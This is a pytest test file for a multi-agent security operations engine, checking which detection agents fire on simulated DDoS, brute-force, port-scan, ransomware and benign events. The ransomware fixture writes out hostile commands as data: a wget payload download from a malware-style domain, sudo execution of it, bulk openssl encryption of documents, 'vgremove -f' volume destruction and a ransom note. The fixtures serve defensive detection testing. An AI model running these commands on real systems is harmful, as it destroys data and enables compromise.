import os
import sys
from datetime import datetime, timezone, timedelta

import pytest
from sqlalchemy import create_engine
from sqlalchemy.orm import sessionmaker

sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..")))

from app.database import Base
from app.models.agent import AgentExecution, AgentFinding
from app.models.event import SecurityEvent
from app.services.detection_service import evaluate_event_with_rolling_window, seed_detection_rules
from app.services.threat_intel_service import seed_threat_intelligence
from app.agents.orchestrator import AGENT_REGISTRY, MultiAgentSOCEngine


@pytest.fixture()
def db_session():
    engine = create_engine("sqlite:///:memory:", connect_args={"check_same_thread": False})
    Base.metadata.create_all(bind=engine)
    Session = sessionmaker(autocommit=False, autoflush=False, bind=engine)
    session = Session()
    seed_detection_rules(session)
    seed_threat_intelligence(session)
    try:
        yield session
    finally:
        session.close()


def _counts(db_session):
    return {
        name: {
            "findings": db_session.query(AgentFinding).filter(AgentFinding.agent_name == name).count(),
            "runs": db_session.query(AgentExecution).filter(AgentExecution.agent_name == name).count(),
        }
        for name in AGENT_REGISTRY
    }


def _ingest_and_dispatch(db_session, events):
    soc = MultiAgentSOCEngine(db_session)
    for evt in events:
        db_session.add(evt)
        db_session.commit()
        det = evaluate_event_with_rolling_window(db_session, evt)
        soc.dispatch_event_driven_pipeline(evt, det)


def test_ddos_updates_only_network_agent(db_session):
    now = datetime.now(timezone.utc)
    ddos_ips = ["45.142.212.100", "91.108.4.200", "5.188.206.15", "194.165.16.82", "185.234.218.5"]
    events = [
        SecurityEvent(
            event_id=f"EVT-DDOS-{i}",
            timestamp=now + timedelta(seconds=i),
            event_type="network_connection",
            severity="HIGH",
            source_ip=ip,
            destination_ip="10.0.0.14",
            destination_port=80,
            protocol="TCP",
            host="vm-endpoint-01",
            command_line=f"GET / HTTP/1.1 DDoS flood from {ip}",
            raw_payload=f"DDoS HTTP flood from {ip} -> 10.0.0.14:80",
        )
        for i, ip in enumerate(ddos_ips)
    ]
    _ingest_and_dispatch(db_session, events)
    counts = _counts(db_session)

    assert counts["Network Monitoring Agent"]["findings"] >= 1
    assert counts["Network Monitoring Agent"]["runs"] == len(events)
    assert counts["Authentication Agent"] == {"findings": 0, "runs": 0}
    assert counts["Endpoint Agent"] == {"findings": 0, "runs": 0}
    assert counts["Malicious Behaviour Agent"] == {"findings": 0, "runs": 0}
    assert counts["Threat Intelligence Agent"] == {"findings": 0, "runs": 0}


def test_brute_force_unknown_ip_updates_only_auth_domain(db_session):
    now = datetime.now(timezone.utc)
    events = [
        SecurityEvent(
            event_id=f"EVT-BF-LOCAL-{i}",
            timestamp=now + timedelta(seconds=i),
            event_type="authentication",
            severity="HIGH" if i >= 2 else "MEDIUM",
            source_ip="198.51.100.200",  # Not in CTI
            destination_ip="10.0.0.14",
            destination_port=22,
            username="alice",
            host="vm-endpoint-01",
            file_action="FAILED",
            command_line="sshd: Failed password for alice from 198.51.100.200",
        )
        for i in range(4)
    ]
    _ingest_and_dispatch(db_session, events)
    counts = _counts(db_session)

    assert counts["Authentication Agent"]["findings"] >= 1
    assert counts["Authentication Agent"]["runs"] == len(events)
    assert counts["Network Monitoring Agent"] == {"findings": 0, "runs": 0}
    assert counts["Endpoint Agent"] == {"findings": 0, "runs": 0}
    assert counts["Malicious Behaviour Agent"] == {"findings": 0, "runs": 0}
    assert counts["Threat Intelligence Agent"] == {"findings": 0, "runs": 0}


def test_benign_normal_events_produce_zero_findings(db_session):
    now = datetime.now(timezone.utc)
    events = [
        SecurityEvent(
            event_id="EVT-BENIGN-1",
            timestamp=now,
            event_type="network_connection",
            severity="INFO",
            source_ip="10.0.0.50",
            destination_ip="10.0.0.14",
            destination_port=443,
            protocol="TCP",
            host="vm-endpoint-01",
            command_line="HTTPS health check",
        ),
        SecurityEvent(
            event_id="EVT-BENIGN-2",
            timestamp=now + timedelta(seconds=1),
            event_type="authentication",
            severity="INFO",
            source_ip="10.0.0.50",
            destination_ip="10.0.0.14",
            destination_port=22,
            username="alice",
            host="vm-endpoint-01",
            file_action="SUCCESS",
            command_line="sshd: Accepted publickey for alice",
        ),
    ]
    _ingest_and_dispatch(db_session, events)
    counts = _counts(db_session)

    for name, c in counts.items():
        assert c["findings"] == 0, f"{name} produced unexpected finding on benign traffic"


def test_portscan_does_not_update_auth_endpoint_or_behaviour(db_session):
    now = datetime.now(timezone.utc)
    ports = [21, 22, 23, 80, 443, 445, 3306]
    events = [
        SecurityEvent(
            event_id=f"EVT-SCAN-{p}",
            timestamp=now + timedelta(seconds=idx),
            event_type="network_connection",
            severity="MEDIUM",
            source_ip="198.51.100.201",  # Not in CTI
            destination_ip="10.0.0.14",
            destination_port=p,
            protocol="TCP",
            host="vm-endpoint-01",
            command_line=f"TCP SYN probe port {p}",
        )
        for idx, p in enumerate(ports)
    ]
    _ingest_and_dispatch(db_session, events)
    counts = _counts(db_session)

    assert counts["Network Monitoring Agent"]["findings"] >= 1
    assert counts["Authentication Agent"] == {"findings": 0, "runs": 0}
    assert counts["Endpoint Agent"] == {"findings": 0, "runs": 0}
    assert counts["Malicious Behaviour Agent"] == {"findings": 0, "runs": 0}
    assert counts["Threat Intelligence Agent"] == {"findings": 0, "runs": 0}


def test_ransomware_updates_endpoint_and_behaviour_not_network_or_auth(db_session):
    now = datetime.now(timezone.utc)
    events = [
        SecurityEvent(
            event_id="EVT-RANSOM-1",
            timestamp=now,
            event_type="process_execution",
            severity="HIGH",
            username="ubuntu",
            host="vm-endpoint-01",
            process_name="wget",
            command_line="wget -q https://malware-c2-drop.xyz/locker.sh -O /tmp/.locker",
        ),
        SecurityEvent(
            event_id="EVT-RANSOM-2",
            timestamp=now + timedelta(seconds=1),
            event_type="privilege_escalation",
            severity="CRITICAL",
            username="ubuntu",
            host="vm-endpoint-01",
            command_line="sudo chmod +x /tmp/.locker && sudo bash /tmp/.locker",
        ),
        SecurityEvent(
            event_id="EVT-RANSOM-3",
            timestamp=now + timedelta(seconds=2),
            event_type="file_access",
            severity="CRITICAL",
            username="root",
            host="vm-endpoint-01",
            process_name="openssl",
            file_action="ENCRYPT",
            command_line="find /home -name '*.docx' -exec openssl enc -aes-256-cbc {} \\;",
        ),
        SecurityEvent(
            event_id="EVT-RANSOM-4",
            timestamp=now + timedelta(seconds=3),
            event_type="process_execution",
            severity="CRITICAL",
            username="root",
            host="vm-endpoint-01",
            process_name="vgremove",
            file_action="INHIBIT_SYSTEM_RECOVERY",
            command_line="vgremove -f vg0",
        ),
        SecurityEvent(
            event_id="EVT-RANSOM-5",
            timestamp=now + timedelta(seconds=4),
            event_type="file_access",
            severity="CRITICAL",
            username="root",
            host="vm-endpoint-01",
            file_path="/home/ubuntu/README_RANSOM.txt",
            file_action="CREATE",
            command_line="echo 'PAY RANSOM' > /home/ubuntu/README_RANSOM.txt",
        ),
    ]
    _ingest_and_dispatch(db_session, events)
    counts = _counts(db_session)

    assert counts["Endpoint Agent"]["findings"] >= 4
    assert counts["Malicious Behaviour Agent"]["findings"] >= 1
    assert counts["Correlation Agent"]["findings"] >= 1
    assert counts["Attack-Path Analysis Agent"]["findings"] >= 1
    assert counts["Investigation Agent"]["findings"] >= 1
    assert counts["Response Agent"]["findings"] >= 1

    assert counts["Authentication Agent"] == {"findings": 0, "runs": 0}
    assert counts["Network Monitoring Agent"] == {"findings": 0, "runs": 0}
    assert counts["Threat Intelligence Agent"] == {"findings": 0, "runs": 0}


def test_sequential_unrelated_attacks_on_same_host_do_not_cross_trigger_agents(db_session):
    """
    Port scan followed by brute force from a different external IP on the same host
    must NOT falsely trigger Malicious Behaviour Agent or Endpoint Agent.
    """
    now = datetime.now(timezone.utc)
    scan_events = [
        SecurityEvent(
            event_id=f"EVT-SEQ-SCAN-{p}",
            timestamp=now + timedelta(seconds=i),
            event_type="network_connection",
            severity="MEDIUM",
            source_ip="198.51.100.201",
            destination_ip="10.0.0.14",
            destination_port=p,
            protocol="TCP",
            host="vm-endpoint-01",
            command_line=f"TCP SYN probe port {p}",
        )
        for i, p in enumerate([21, 22, 80, 443])
    ]
    _ingest_and_dispatch(db_session, scan_events)

    bf_events = [
        SecurityEvent(
            event_id=f"EVT-SEQ-BF-{i}",
            timestamp=now + timedelta(seconds=10 + i),
            event_type="authentication",
            severity="HIGH",
            source_ip="198.51.100.202",
            destination_ip="10.0.0.14",
            destination_port=22,
            username="ubuntu",
            host="vm-endpoint-01",
            file_action="FAILED",
            command_line="sshd: Failed password for ubuntu from 198.51.100.202",
        )
        for i in range(4)
    ]
    _ingest_and_dispatch(db_session, bf_events)
    counts = _counts(db_session)

    assert counts["Network Monitoring Agent"]["findings"] >= 1
    assert counts["Authentication Agent"]["findings"] >= 1
    assert counts["Endpoint Agent"] == {"findings": 0, "runs": 0}
    assert counts["Malicious Behaviour Agent"] == {"findings": 0, "runs": 0}
    assert counts["Threat Intelligence Agent"] == {"findings": 0, "runs": 0}


def test_success_post_burst_auth_is_not_double_counted_as_failed_login(db_session):
    now = datetime.now(timezone.utc)
    evt = SecurityEvent(
        event_id="EVT-EXFIL-AUTH-1",
        timestamp=now,
        event_type="authentication",
        severity="CRITICAL",
        source_ip="198.51.100.23",
        destination_ip="10.0.0.14",
        destination_port=22,
        username="ubuntu",
        host="vm-endpoint-01",
        file_action="SUCCESS_POST_BURST",
        command_line="sshd: Accepted password for ubuntu from 198.51.100.23 port 55123",
    )
    _ingest_and_dispatch(db_session, [evt])
    counts = _counts(db_session)

    assert counts["Authentication Agent"]["findings"] == 1
    assert counts["Endpoint Agent"] == {"findings": 0, "runs": 0}
    assert counts["Network Monitoring Agent"] == {"findings": 0, "runs": 0}


def test_ongoing_attack_does_not_inflate_findings_or_duplicate_actions(db_session):
    """
    Multiple events in the same brute-force attack from one IP must aggregate findings
    rather than creating N duplicate findings and N duplicate BLOCK_IP actions.
    """
    from app.models.incident import Incident
    from app.models.response import ResponseAction
    from app.services import llm_service

    orig_gemini = llm_service._call_gemini_api
    llm_service._call_gemini_api = lambda *a, **kw: None
    try:
        now = datetime.now(timezone.utc)
        events = [
            SecurityEvent(
                event_id=f"EVT-INF-BF-{i}",
                timestamp=now + timedelta(seconds=i),
                event_type="authentication",
                severity="HIGH" if i >= 3 else "MEDIUM",
                source_ip="185.220.101.45",
                destination_ip="10.0.0.14",
                destination_port=22,
                username=f"user{i % 3}",
                host="vm-endpoint-01",
                file_action="FAILED",
                command_line=f"sshd: Failed password for user{i % 3} from 185.220.101.45",
            )
            for i in range(10)
        ]
        _ingest_and_dispatch(db_session, events)
        counts = _counts(db_session)

        assert counts["Threat Intelligence Agent"]["findings"] == 1
        assert counts["Anomaly Detection Agent"]["findings"] == 1
        assert counts["Authentication Agent"]["findings"] <= 3
        assert counts["Network Monitoring Agent"] == {"findings": 0, "runs": 0}
        assert counts["Endpoint Agent"] == {"findings": 0, "runs": 0}

        inc = db_session.query(Incident).first()
        assert inc is not None
        assert not any("LOCAL_CTI_DATABASE" in ip for ip in (inc.affected_ips or []))

        block_actions = (
            db_session.query(ResponseAction)
            .filter(ResponseAction.incident_id == inc.incident_id, ResponseAction.action_type == "BLOCK_IP")
            .all()
        )
        assert len(block_actions) == 1
        assert block_actions[0].target_value == "185.220.101.45"
    finally:
        llm_service._call_gemini_api = orig_gemini
